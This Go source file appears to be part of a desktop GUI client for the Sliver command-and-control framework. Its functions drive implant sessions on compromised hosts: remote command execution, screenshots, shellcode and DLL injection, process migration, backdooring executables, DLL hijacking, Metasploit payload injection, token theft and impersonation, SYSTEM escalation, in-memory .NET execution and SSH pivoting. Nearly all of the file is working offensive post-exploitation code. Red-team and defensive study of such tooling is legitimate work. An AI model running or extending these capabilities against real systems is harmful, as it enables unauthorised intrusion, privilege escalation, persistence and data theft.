package app

import (
	"bytes"
	"compress/gzip"
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"sliver-gui/internal/sliverclient"

	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"github.com/wailsapp/wails/v2/pkg/runtime"
	"google.golang.org/protobuf/proto"
)

// ─── Sessions ────────────────────────────────────────────────────────────────

type SessionView struct {
	ID          string `json:"id"`
	Name        string `json:"name"`
	Hostname    string `json:"hostname"`
	Username    string `json:"username"`
	OS          string `json:"os"`
	Arch        string `json:"arch"`
	Transport   string `json:"transport"`
	RemoteAddr  string `json:"remoteAddress"`
	LastCheckin string `json:"lastCheckin"`
	PID         int32  `json:"pid"`
	IsDead      bool   `json:"isDead"`
}

func (a *App) ListSessions() ([]SessionView, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, err
	}
	sessions, err := client.ListSessions(a.ctx)
	if err != nil {
		return nil, err
	}
	out := make([]SessionView, 0, len(sessions))
	for _, s := range sessions {
		out = append(out, sessionToView(s))
	}
	return out, nil
}

func sessionToView(s *clientpb.Session) SessionView {
	return SessionView{
		ID:          s.ID,
		Name:        s.Name,
		Hostname:    s.Hostname,
		Username:    s.Username,
		OS:          s.OS,
		Arch:        s.Arch,
		Transport:   s.Transport,
		RemoteAddr:  s.RemoteAddress,
		LastCheckin: time.Unix(s.LastCheckin, 0).Format("15:04:05"),
		PID:         s.PID,
		IsDead:      s.IsDead,
	}
}

// lookupSession resolves target metadata once for callers that need both
// platform information and the locale used to decode command output.
func (a *App) lookupSession(client *sliverclient.Client, sessionID string) (*clientpb.Session, error) {
	sessions, err := client.ListSessions(a.ctx)
	if err != nil {
		return nil, err
	}
	for _, session := range sessions {
		if session.GetID() == sessionID {
			return session, nil
		}
	}
	return nil, nil
}

func (a *App) RenameSession(sessionID, newName string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	return client.RenameSession(a.ctx, sessionID, newName)
}

func (a *App) KillSession(sessionID string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.Kill(a.ctx, &sliverpb.KillReq{
		Force:   false,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// ─── Execute ─────────────────────────────────────────────────────────────────

type ExecResult struct {
	Stdout string `json:"stdout"`
	Stderr string `json:"stderr"`
	Status uint32 `json:"status"`
	Error  string `json:"error,omitempty"`
}

func (a *App) ExecuteCommand(sessionID, command string) ExecResult {
	client, err := a.requireClient()
	if err != nil {
		return ExecResult{Error: err.Error()}
	}
	a.audit.log("command", sessionID, command)
	session, _ := a.lookupSession(client, sessionID)
	sessionOS := strings.ToLower(session.GetOS())
	sessionLocale := session.GetLocale()
	var exePath string
	var args []string
	if strings.Contains(sessionOS, "windows") {
		exePath = "cmd.exe"
		args = []string{"/c", command}
	} else {
		exePath = "/bin/sh"
		args = []string{"-c", command}
	}
	resp, err := client.RPC.Execute(a.ctx, &sliverpb.ExecuteReq{
		Path:    exePath,
		Args:    args,
		Output:  true,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ExecResult{Error: err.Error()}
	}
	return ExecResult{
		Stdout: decodeText(resp.Stdout, sessionLocale),
		Stderr: decodeText(resp.Stderr, sessionLocale),
		Status: resp.Status,
	}
}

// RunExecute runs a program on the target directly (Sliver's `execute`), without
// wrapping it in a shell. Use this for `execute <path> [args...]`.
func (a *App) RunExecute(sessionID, path string, args []string) ExecResult {
	client, err := a.requireClient()
	if err != nil {
		return ExecResult{Error: err.Error()}
	}
	session, _ := a.lookupSession(client, sessionID)
	resp, err := client.RPC.Execute(a.ctx, &sliverpb.ExecuteReq{
		Path:    path,
		Args:    args,
		Output:  true,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ExecResult{Error: err.Error()}
	}
	return ExecResult{Stdout: decodeText(resp.Stdout, session.GetLocale()), Stderr: decodeText(resp.Stderr, session.GetLocale()), Status: resp.Status}
}

// ─── Screenshot ──────────────────────────────────────────────────────────────

func (a *App) TakeScreenshot(sessionID string) (string, error) {
	client, err := a.requireClient()
	if err != nil {
		return "", err
	}
	resp, err := client.RPC.Screenshot(a.ctx, &sliverpb.ScreenshotReq{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return "", err
	}
	return "data:image/png;base64," + base64.StdEncoding.EncodeToString(resp.Data), nil
}

// ─── Process List ────────────────────────────────────────────────────────────

type ProcessView struct {
	PID        int32  `json:"pid"`
	PPID       int32  `json:"ppid"`
	Executable string `json:"executable"`
	Owner      string `json:"owner"`
	Arch       string `json:"arch"`
	CmdLine    string `json:"cmdLine"`
}

func (a *App) GetProcessList(sessionID string) ([]ProcessView, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, err
	}
	resp, err := client.RPC.Ps(a.ctx, &sliverpb.PsReq{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return nil, err
	}
	out := make([]ProcessView, 0, len(resp.Processes))
	for _, p := range resp.Processes {
		out = append(out, ProcessView{
			PID:        p.Pid,
			PPID:       p.Ppid,
			Executable: p.Executable,
			Owner:      p.Owner,
			Arch:       p.Architecture,
			CmdLine:    strings.Join(p.CmdLine, " "),
		})
	}
	return out, nil
}

func (a *App) KillRemoteProcess(sessionID string, pid uint32) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.Terminate(a.ctx, &sliverpb.TerminateReq{
		Pid:     int32(pid),
		Force:   false,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// ─── Netstat ─────────────────────────────────────────────────────────────────

type NetstatEntry struct {
	LocalAddr  string `json:"localAddr"`
	RemoteAddr string `json:"remoteAddr"`
	Protocol   string `json:"protocol"`
	State      string `json:"state"`
	PID        uint32 `json:"pid"`
	Process    string `json:"process"`
}

func (a *App) GetNetstat(sessionID string) ([]NetstatEntry, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, err
	}
	resp, err := client.RPC.Netstat(a.ctx, &sliverpb.NetstatReq{
		TCP:       true,
		UDP:       true,
		IP4:       true,
		IP6:       true,
		Listening: true,
		Request:   &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return nil, err
	}
	out := make([]NetstatEntry, 0, len(resp.Entries))
	for _, e := range resp.Entries {
		local, remote := "", ""
		if e.LocalAddr != nil {
			local = fmt.Sprintf("%s:%d", e.LocalAddr.Ip, e.LocalAddr.Port)
		}
		if e.RemoteAddr != nil {
			remote = fmt.Sprintf("%s:%d", e.RemoteAddr.Ip, e.RemoteAddr.Port)
		}
		var pid uint32
		var proc string
		if e.Process != nil {
			pid = uint32(e.Process.Pid)
			proc = e.Process.Executable
		}
		out = append(out, NetstatEntry{
			LocalAddr:  local,
			RemoteAddr: remote,
			Protocol:   e.Protocol,
			State:      e.SkState,
			PID:        pid,
			Process:    proc,
		})
	}
	return out, nil
}

// ─── Env Vars ────────────────────────────────────────────────────────────────

type EnvVar struct {
	Key   string `json:"key"`
	Value string `json:"value"`
}

func (a *App) GetEnvVars(sessionID string) ([]EnvVar, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, err
	}
	resp, err := client.RPC.GetEnv(a.ctx, &sliverpb.EnvReq{
		Name:    "",
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return nil, err
	}
	out := make([]EnvVar, 0, len(resp.Variables))
	for _, v := range resp.Variables {
		out = append(out, EnvVar{Key: v.Key, Value: v.Value})
	}
	return out, nil
}

func (a *App) SetEnvVar(sessionID, key, value string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.SetEnv(a.ctx, &sliverpb.SetEnvReq{
		Variable: &commonpb.EnvVar{Key: key, Value: value},
		Request:  &commonpb.Request{SessionID: sessionID},
	})
	return err
}

func (a *App) UnsetEnvVar(sessionID, key string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.UnsetEnv(a.ctx, &sliverpb.UnsetEnvReq{
		Name:    key,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// ─── Network / Privileges / Memory ─────────────────────────────────────────────

type NetInterfaceView struct {
	Name string   `json:"name"`
	MAC  string   `json:"mac"`
	IPs  []string `json:"ips"`
}

func (a *App) Ifconfig(sessionID string) ([]NetInterfaceView, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, err
	}
	resp, err := client.RPC.Ifconfig(a.ctx, &sliverpb.IfconfigReq{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return nil, err
	}
	out := make([]NetInterfaceView, 0, len(resp.NetInterfaces))
	for _, ni := range resp.NetInterfaces {
		out = append(out, NetInterfaceView{Name: ni.Name, MAC: ni.MAC, IPs: ni.IPAddresses})
	}
	return out, nil
}

type PrivEntry struct {
	Name        string `json:"name"`
	Description string `json:"description"`
	Enabled     bool   `json:"enabled"`
}

type PrivsResult struct {
	Integrity   string      `json:"integrity"`
	ProcessName string      `json:"processName"`
	Privs       []PrivEntry `json:"privs"`
}

func (a *App) GetPrivs(sessionID string) (PrivsResult, error) {
	client, err := a.requireClient()
	if err != nil {
		return PrivsResult{}, err
	}
	resp, err := client.RPC.GetPrivs(a.ctx, &sliverpb.GetPrivsReq{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return PrivsResult{}, err
	}
	out := PrivsResult{Integrity: resp.ProcessIntegrity, ProcessName: resp.ProcessName}
	for _, p := range resp.PrivInfo {
		out.Privs = append(out.Privs, PrivEntry{Name: p.Name, Description: p.Description, Enabled: p.Enabled})
	}
	return out, nil
}

// ─── Advanced execution / privilege (session) ───────────────────────────────────

// RunAs runs a program as another user (Windows).
func (a *App) RunAs(sessionID, username, domain, password, program, args string) (string, error) {
	client, err := a.requireClient()
	if err != nil {
		return "", err
	}
	resp, err := client.RPC.RunAs(a.ctx, &sliverpb.RunAsReq{
		Username:    username,
		Domain:      domain,
		Password:    password,
		ProcessName: program,
		Args:        args,
		Request:     &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return "", err
	}
	return resp.Output, nil
}

// Migrate injects the implant into another process (pid), building the payload
// from a saved implant profile's config.
func (a *App) Migrate(sessionID string, pid uint32, profileName string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	cfg, err := a.profileConfig(profileName)
	if err != nil {
		return err
	}
	prepareInjectionConfig(cfg)
	_, err = client.RPC.Migrate(a.ctx, &clientpb.MigrateReq{
		Pid:     pid,
		Config:  cfg,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// profileConfig fetches a saved implant profile's config by name.
func (a *App) profileConfig(name string) (*clientpb.ImplantConfig, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, err
	}
	profiles, err := client.RPC.ImplantProfiles(a.ctx, &commonpb.Empty{})
	if err != nil {
		return nil, err
	}
	for _, p := range profiles.Profiles {
		if p.Name == name {
			return cloneProfileConfig(name, p.Config)
		}
	}
	return nil, fmt.Errorf("implant profile %q not found — create one in the Profiles panel first", name)
}

func cloneProfileConfig(name string, config *clientpb.ImplantConfig) (*clientpb.ImplantConfig, error) {
	if config == nil {
		return nil, fmt.Errorf("profile %q has no config", name)
	}
	if len(config.C2) == 0 {
		return nil, fmt.Errorf("profile %q has no C2 URL", name)
	}
	cloned := proto.Clone(config).(*clientpb.ImplantConfig)
	// A saved profile is a template for a new build, never a database entity to
	// reload. Identity fields would let the server ignore target/format changes.
	cloned.ID = ""
	cloned.ImplantProfileID = ""
	cloned.ImplantBuilds = nil
	// Old protobufs omitted fields that the direct Generate RPC requires. Fill
	// only invalid/zero defaults; explicit false and other valid zero values stay.
	if cloned.WGKeyExchangePort == 0 {
		cloned.WGKeyExchangePort = 1337
	}
	if cloned.WGTcpCommsPort == 0 {
		cloned.WGTcpCommsPort = 8888
	}
	if cloned.TemplateName == "" {
		cloned.TemplateName = "sliver"
	}
	if cloned.HTTPC2ConfigName == "" {
		cloned.HTTPC2ConfigName = "default"
	}
	return cloned, nil
}

func prepareInjectionConfig(config *clientpb.ImplantConfig) {
	applyOutputFormat(config, clientpb.OutputFormat_SHELLCODE, false)
	if config.ShellcodeConfig == nil {
		config.ShellcodeConfig = &clientpb.ShellcodeConfig{
			Compress: 2, Entropy: 3, ExitOpt: 1, Bypass: 3, Headers: 1,
		}
	}
}

// ExecuteShellcode injects shellcode (opened via a native dialog) into a process.
// pid 0 = the implant's own process.
func (a *App) ExecuteShellcode(sessionID, localPath string, pid uint32) AssemblyResult {
	client, err := a.requireClient()
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	data, err := a.readLocalOrDialog(localPath, "Select shellcode (.bin)")
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	_, err = client.RPC.Task(a.ctx, &sliverpb.TaskReq{
		Data:     data,
		Pid:      pid,
		RWXPages: true,
		Request:  &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	return AssemblyResult{Output: "[+] shellcode injected"}
}

// SpawnDll reflectively loads a DLL (opened via a native dialog) into a process.
func (a *App) SpawnDll(sessionID, localPath, args, entryPoint string) AssemblyResult {
	client, err := a.requireClient()
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	data, err := a.readLocalOrDialog(localPath, "Select reflective DLL")
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	ep := entryPoint
	if ep == "" {
		ep = "ReflectiveLoader"
	}
	_, err = client.RPC.SpawnDll(a.ctx, &sliverpb.InvokeSpawnDllReq{
		Data:        data,
		ProcessName: "notepad.exe",
		Args:        strings.Fields(args),
		EntryPoint:  ep,
		Request:     &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	return AssemblyResult{Output: "[+] DLL spawned"}
}

// ─── Post-exploitation: backdoor / dllhijack / msf (session) ─────────────────────

// Backdoor injects an implant (from a profile) into an existing PE on the target.
func (a *App) Backdoor(sessionID, remoteFilePath, profileName string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.Backdoor(a.ctx, &clientpb.BackdoorReq{
		FilePath:    remoteFilePath,
		ProfileName: profileName,
		Request:     &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// DllHijack plants a hijacking DLL at TargetLocation, cloning exports from a
// reference DLL and embedding an implant (from a profile).
func (a *App) DllHijack(sessionID, referenceDLLPath, targetLocation, profileName string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.HijackDLL(a.ctx, &clientpb.DllHijackReq{
		ReferenceDLLPath: referenceDLLPath,
		TargetLocation:   targetLocation,
		ProfileName:      profileName,
		Request:          &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// MsfInject runs a Metasploit payload in the session's own process.
func (a *App) MsfInject(sessionID, payload, lhost string, lport uint32) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.Msf(a.ctx, &clientpb.MSFReq{
		Payload: payload,
		LHost:   lhost,
		LPort:   lport,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// MsfRemoteInject runs a Metasploit payload injected into another process (pid).
func (a *App) MsfRemoteInject(sessionID, payload, lhost string, lport, pid uint32) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.MsfRemote(a.ctx, &clientpb.MSFRemoteReq{
		Payload: payload,
		LHost:   lhost,
		LPort:   lport,
		PID:     pid,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// ─── Token / Privilege (Windows) ───────────────────────────────────────────────

func (a *App) CurrentTokenOwner(sessionID string) (string, error) {
	client, err := a.requireClient()
	if err != nil {
		return "", err
	}
	resp, err := client.RPC.CurrentTokenOwner(a.ctx, &sliverpb.CurrentTokenOwnerReq{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return "", err
	}
	return resp.Output, nil
}

// MakeToken creates a new logon session token from credentials (logon type 9 =
// NEW_CREDENTIALS, the sliver default).
func (a *App) MakeToken(sessionID, username, domain, password string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.MakeToken(a.ctx, &sliverpb.MakeTokenReq{
		Username:  username,
		Domain:    domain,
		Password:  password,
		LogonType: 9,
		Request:   &commonpb.Request{SessionID: sessionID},
	})
	return err
}

func (a *App) ImpersonateUser(sessionID, username string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.Impersonate(a.ctx, &sliverpb.ImpersonateReq{
		Username: username,
		Request:  &commonpb.Request{SessionID: sessionID},
	})
	return err
}

func (a *App) RevToSelf(sessionID string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.RevToSelf(a.ctx, &sliverpb.RevToSelfReq{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// GetSystem migrates into a SYSTEM-owned process by spawning implant shellcode.
// It needs an implant config, which we pull from a saved implant profile.
func (a *App) GetSystem(sessionID, hostingProcess, profileName string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	cfg, err := a.profileConfig(profileName)
	if err != nil {
		return err
	}
	prepareInjectionConfig(cfg)
	if hostingProcess == "" {
		hostingProcess = "spoolsv.exe"
	}
	_, err = client.RPC.GetSystem(a.ctx, &clientpb.GetSystemReq{
		HostingProcess: hostingProcess,
		Config:         cfg,
		Request:        &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// ─── Assembly / Shellcode Execution ─────────────────────────────────────────────

type AssemblyResult struct {
	Output string `json:"output"`
	Error  string `json:"error,omitempty"`
}

// ExecuteAssembly runs a .NET assembly in-memory. Opens a native file picker for
// the assembly bytes.
// readLocalOrDialog reads a local file on the operator machine. If localPath is
// empty it opens a native file-open dialog instead. Lets console commands pass
// an explicit path (execute-assembly <path>) or fall back to a picker.
func (a *App) readLocalOrDialog(localPath, title string) ([]byte, error) {
	if localPath == "" {
		p, err := a.safeOpenFileDialog(runtime.OpenDialogOptions{Title: a.dialogText(title)})
		if err != nil || p == "" {
			return nil, fmt.Errorf("selection cancelled")
		}
		localPath = p
	}
	data, err := os.ReadFile(localPath)
	if err != nil {
		return nil, fmt.Errorf("read local file: %w", err)
	}
	return data, nil
}

func (a *App) ExecuteAssembly(sessionID, localPath, args string) AssemblyResult {
	client, err := a.requireClient()
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	data, err := a.readLocalOrDialog(localPath, "Select .NET assembly (.exe)")
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	session, _ := a.lookupSession(client, sessionID)
	resp, err := client.RPC.ExecuteAssembly(a.ctx, &sliverpb.ExecuteAssemblyReq{
		Assembly:  data,
		Arguments: strings.Fields(args),
		Process:   "notepad.exe",
		Request:   &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	return AssemblyResult{Output: decodeText(resp.Output, session.GetLocale())}
}

// Sideload loads and runs a shared library / DLL in a sacrificial process.
func (a *App) Sideload(sessionID, localPath, args, entryPoint string) AssemblyResult {
	client, err := a.requireClient()
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	data, err := a.readLocalOrDialog(localPath, "Select DLL / shared library to sideload")
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	resp, err := client.RPC.Sideload(a.ctx, &sliverpb.SideloadReq{
		Data:        data,
		Args:        strings.Fields(args),
		EntryPoint:  entryPoint,
		ProcessName: "notepad.exe",
		Request:     &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return AssemblyResult{Error: err.Error()}
	}
	return AssemblyResult{Output: resp.Result}
}

// ─── Service Management (Windows) ───────────────────────────────────────────────

type ServiceView struct {
	Name        string `json:"name"`
	DisplayName string `json:"displayName"`
	Status      string `json:"status"`
	StartupType string `json:"startupType"`
	BinPath     string `json:"binPath"`
	Account     string `json:"account"`
	Description string `json:"description"`
}

// serviceStatusLabel maps a Windows SERVICE_STATUS code to a readable label.
func serviceStatusLabel(code uint32, lang string) string {
	switch code {
	case 1:
		return localizedText(lang, "Stopped", "已停止")
	case 2:
		return localizedText(lang, "StartPending", "正在启动")
	case 3:
		return localizedText(lang, "StopPending", "正在停止")
	case 4:
		return localizedText(lang, "Running", "正在运行")
	case 5:
		return localizedText(lang, "ContinuePending", "正在继续")
	case 6:
		return localizedText(lang, "PausePending", "正在暂停")
	case 7:
		return localizedText(lang, "Paused", "已暂停")
	default:
		return localizedText(lang, fmt.Sprintf("Unknown(%d)", code), fmt.Sprintf("未知(%d)", code))
	}
}

// serviceStartupLabel maps a Windows service start-type code to a label.
func serviceStartupLabel(code uint32, lang string) string {
	switch code {
	case 0:
		return localizedText(lang, "Boot", "引导")
	case 1:
		return localizedText(lang, "System", "系统")
	case 2:
		return localizedText(lang, "Automatic", "自动")
	case 3:
		return localizedText(lang, "Manual", "手动")
	case 4:
		return localizedText(lang, "Disabled", "已禁用")
	default:
		return ""
	}
}

func serviceView(d *sliverpb.ServiceDetails, lang string) ServiceView {
	if d == nil {
		return ServiceView{}
	}
	return ServiceView{
		Name:        d.Name,
		DisplayName: d.DisplayName,
		Description: d.Description,
		Status:      serviceStatusLabel(d.Status, lang),
		StartupType: serviceStartupLabel(d.StartupType, lang),
		BinPath:     d.BinPath,
		Account:     d.Account,
	}
}

// ListServices enumerates Windows services on the target via the native
// `Services` RPC. hostname may be "" for the local host.
func (a *App) ListServices(sessionID string) ([]ServiceView, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, err
	}
	resp, err := client.RPC.Services(a.ctx, &sliverpb.ServicesReq{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return nil, err
	}
	if resp.Error != "" {
		return nil, fmt.Errorf("%s", resp.Error)
	}
	out := make([]ServiceView, 0, len(resp.Details))
	lang := a.currentLanguage()
	for _, d := range resp.Details {
		out = append(out, serviceView(d, lang))
	}
	return out, nil
}

// parseCSVLine parses a single simple RFC-4180-ish CSV row (double-quoted fields).
func parseCSVLine(line string) []string {
	var fields []string
	var sb strings.Builder
	inQuotes := false
	for i := 0; i < len(line); i++ {
		c := line[i]
		switch {
		case c == '"':
			if inQuotes && i+1 < len(line) && line[i+1] == '"' {
				sb.WriteByte('"')
				i++
			} else {
				inQuotes = !inQuotes
			}
		case c == ',' && !inQuotes:
			fields = append(fields, sb.String())
			sb.Reset()
		default:
			sb.WriteByte(c)
		}
	}
	fields = append(fields, sb.String())
	return fields
}

func (a *App) StartService(sessionID, hostname, serviceName, binPath string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.StartService(a.ctx, &sliverpb.StartServiceReq{
		ServiceName: serviceName,
		BinPath:     binPath,
		Hostname:    hostname,
		Request:     &commonpb.Request{SessionID: sessionID},
	})
	return err
}

func (a *App) StopService(sessionID, hostname, serviceName string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.StopService(a.ctx, &sliverpb.StopServiceReq{
		ServiceInfo: &sliverpb.ServiceInfoReq{ServiceName: serviceName, Hostname: hostname},
		Request:     &commonpb.Request{SessionID: sessionID},
	})
	return err
}

func (a *App) RemoveService(sessionID, hostname, serviceName string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.RemoveService(a.ctx, &sliverpb.RemoveServiceReq{
		ServiceInfo: &sliverpb.ServiceInfoReq{ServiceName: serviceName, Hostname: hostname},
		Request:     &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// SSHResult is the output of a pivot SSH command.
type SSHResult struct {
	Stdout string `json:"stdout"`
	Stderr string `json:"stderr"`
	Error  string `json:"error,omitempty"`
}

// SSHExec runs a command on a remote host over SSH from the implant (Sliver
// `ssh`). Password auth path; key/kerberos are left to the CLI for now.
func (a *App) SSHExec(sessionID, host string, port int, user, pass, command string) SSHResult {
	client, err := a.requireClient()
	if err != nil {
		return SSHResult{Error: err.Error()}
	}
	if port == 0 {
		port = 22
	}
	a.audit.log("ssh", sessionID, fmt.Sprintf("%s@%s:%d %s", user, host, port, command))
	resp, err := client.RPC.RunSSHCommand(a.ctx, &sliverpb.SSHCommandReq{
		Username: user,
		Hostname: host,
		Port:     uint32(port),
		Password: pass,
		Command:  command,
		Request:  &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return SSHResult{Error: err.Error()}
	}
	return SSHResult{Stdout: resp.StdOut, Stderr: resp.StdErr}
}

// ─── Services (Windows) — native RPC detail/start ───────────────────────────

// ServiceDetail returns full detail for a single named service.
func (a *App) ServiceDetail(sessionID, hostname, name string) (ServiceView, error) {
	client, err := a.requireClient()
	if err != nil {
		return ServiceView{}, err
	}
	resp, err := client.RPC.ServiceDetail(a.ctx, &sliverpb.ServiceDetailReq{
		ServiceInfo: &sliverpb.ServiceInfoReq{ServiceName: name, Hostname: hostname},
		Request:     &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ServiceView{}, err
	}
	return serviceView(resp.Detail, a.currentLanguage()), nil
}

// StartServiceByName starts an existing service by name (Sliver `services start`).
func (a *App) StartServiceByName(sessionID, hostname, name string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	a.audit.log("service-start", sessionID, name)
	_, err = client.RPC.StartServiceByName(a.ctx, &sliverpb.StartServiceByNameReq{
		ServiceInfo: &sliverpb.ServiceInfoReq{ServiceName: name, Hostname: hostname},
		Request:     &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// ─── WASM extensions ────────────────────────────────────────────────────────

// ListWasmExtensions lists registered WASM extensions for a session.
func (a *App) ListWasmExtensions(sessionID string) ([]string, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, err
	}
	resp, err := client.RPC.ListWasmExtensions(a.ctx, &sliverpb.ListWasmExtensionsReq{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return nil, err
	}
	return resp.Names, nil
}

// ─── Session / beacon lifecycle ─────────────────────────────────────────────

// CloseSessionGraceful asks the implant to close the session cleanly (vs. Kill).
func (a *App) CloseSessionGraceful(sessionID string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	a.audit.log("close-session", sessionID, "")
	_, err = client.RPC.CloseSession(a.ctx, &sliverpb.CloseSession{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// ─── Session ping ───────────────────────────────────────────────────────────

// PingSession measures a round-trip to the implant (liveness check).
func (a *App) PingSession(sessionID string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	_, err = client.RPC.Ping(a.ctx, &sliverpb.Ping{
		Nonce:   int32(len(sessionID)),
		Request: &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// ─── Execute (Windows, advanced) ────────────────────────────────────────────

// ExecuteWindowsAdvanced runs a program on a Windows target with token/PPID/
// hide-window options (Sliver `execute` extended flags).
func (a *App) ExecuteWindowsAdvanced(sessionID, path string, args []string, useToken, hideWindow bool, ppid int) ExecResult {
	client, err := a.requireClient()
	if err != nil {
		return ExecResult{Error: err.Error()}
	}
	a.audit.log("execute-windows", sessionID, path+" "+strings.Join(args, " "))
	session, _ := a.lookupSession(client, sessionID)
	resp, err := client.RPC.ExecuteWindows(a.ctx, &sliverpb.ExecuteWindowsReq{
		Path:       path,
		Args:       args,
		Output:     true,
		UseToken:   useToken,
		HideWindow: hideWindow,
		PPid:       uint32(ppid),
		Request:    &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ExecResult{Error: err.Error()}
	}
	return ExecResult{Stdout: decodeText(resp.Stdout, session.GetLocale()), Stderr: decodeText(resp.Stderr, session.GetLocale()), Status: resp.Status}
}

// RegisterWasmExtension uploads and registers a local .wasm module on a session.
func (a *App) RegisterWasmExtension(sessionID, name, wasmPath string) error {
	client, err := a.requireClient()
	if err != nil {
		return err
	}
	raw, err := os.ReadFile(wasmPath)
	if err != nil {
		return err
	}
	var gzbuf bytes.Buffer
	zw := gzip.NewWriter(&gzbuf)
	if _, werr := zw.Write(raw); werr != nil {
		return werr
	}
	zw.Close()
	if name == "" {
		name = strings.TrimSuffix(filepath.Base(wasmPath), ".wasm")
	}
	a.audit.log("wasm-register", sessionID, name)
	_, err = client.RPC.RegisterWasmExtension(a.ctx, &sliverpb.RegisterWasmExtensionReq{
		Name:    name,
		WasmGz:  gzbuf.Bytes(),
		Request: &commonpb.Request{SessionID: sessionID},
	})
	return err
}

// ExecWasmExtension runs a registered WASM extension (non-interactive).
func (a *App) ExecWasmExtension(sessionID, name string, args []string) ExecResult {
	client, err := a.requireClient()
	if err != nil {
		return ExecResult{Error: err.Error()}
	}
	a.audit.log("wasm-exec", sessionID, name+" "+strings.Join(args, " "))
	session, _ := a.lookupSession(client, sessionID)
	resp, err := client.RPC.ExecWasmExtension(a.ctx, &sliverpb.ExecWasmExtensionReq{
		Name:    name,
		Args:    args,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ExecResult{Error: err.Error()}
	}
	return ExecResult{Stdout: decodeText(resp.Stdout, session.GetLocale()), Stderr: decodeText(resp.Stderr, session.GetLocale()), Status: resp.ExitCode}
}
